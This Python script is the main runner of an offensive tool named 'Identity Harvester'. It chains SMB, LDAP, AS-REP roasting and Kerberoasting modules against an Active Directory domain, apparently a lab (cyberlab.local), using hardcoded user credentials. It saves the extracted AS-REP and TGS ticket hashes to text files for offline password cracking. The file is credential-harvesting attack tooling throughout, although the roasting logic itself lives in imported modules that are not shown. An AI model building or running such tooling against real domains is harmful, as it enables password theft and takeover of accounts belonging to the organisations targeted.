import sys
from modules.smb_check import SMBConnectionCheck
from modules.ldap_bind import LDAPBindVerifier
from modules.asrep_scanner import ASREPScanner
from modules.asrep_attack import ASREPRoaster
from modules.kerberoast_scanner import KerberoastScanner
from modules.kerberoast_attack import KerberoastAttacker

def main():
    # --- Configuration ---
    TARGET_IP = "192.168.50.10"
    DOMAIN = "cyberlab.local"
    
    # Credentials
    USERNAME = "danny.support@cyberlab.local"
    PASSWORD = "password!123"

    print(f"\n[+] Starting Identity Harvester against {TARGET_IP} ({DOMAIN})")
    print(f"[+] User Context: {USERNAME}\n")

    modules = [
        SMBConnectionCheck(),
        LDAPBindVerifier(),
        ASREPScanner(),
        ASREPRoaster(),
        KerberoastScanner(),
        KerberoastAttacker() # <-- המודול החדש
    ]

    for module in modules:
        print(f"[*] Running Module: {module.get_name()}...")
        try:
            findings = module.run(TARGET_IP, DOMAIN, USERNAME, PASSWORD)
            
            if findings:
                print(f"    [V] Findings detected ({len(findings)}):")
                for finding in findings:
                    desc = finding.get('description')
                    status = finding.get('status', 'INFO')
                    print(f"        -> STATUS: {status} | {desc}")
                    
                    # --- SAVE AS-REP HASH ---
                    if finding.get('type') == 'hash_extracted':
                        full_hash = finding.get('full_hash')
                        with open("hashes.txt", "w") as f:
                            f.write(full_hash + "\n")
                        print(f"        [+] BOOM! AS-REP Hash saved to 'hashes.txt'")

                    # --- SAVE KERBEROAST HASH (NEW) ---
                    if finding.get('type') == 'tgs_hash_extracted':
                        full_hash = finding.get('full_hash')
                        with open("hashes_tgs.txt", "w") as f:
                            f.write(full_hash + "\n")
                        print(f"        [+] BOOM! TGS Hash saved to 'hashes_tgs.txt'")

            else:
                print("    [-] No findings.")
                
        except Exception as e:
            print(f"    [!] Error running module: {e}")
        print("-" * 30)

if __name__ == "__main__":
    main()
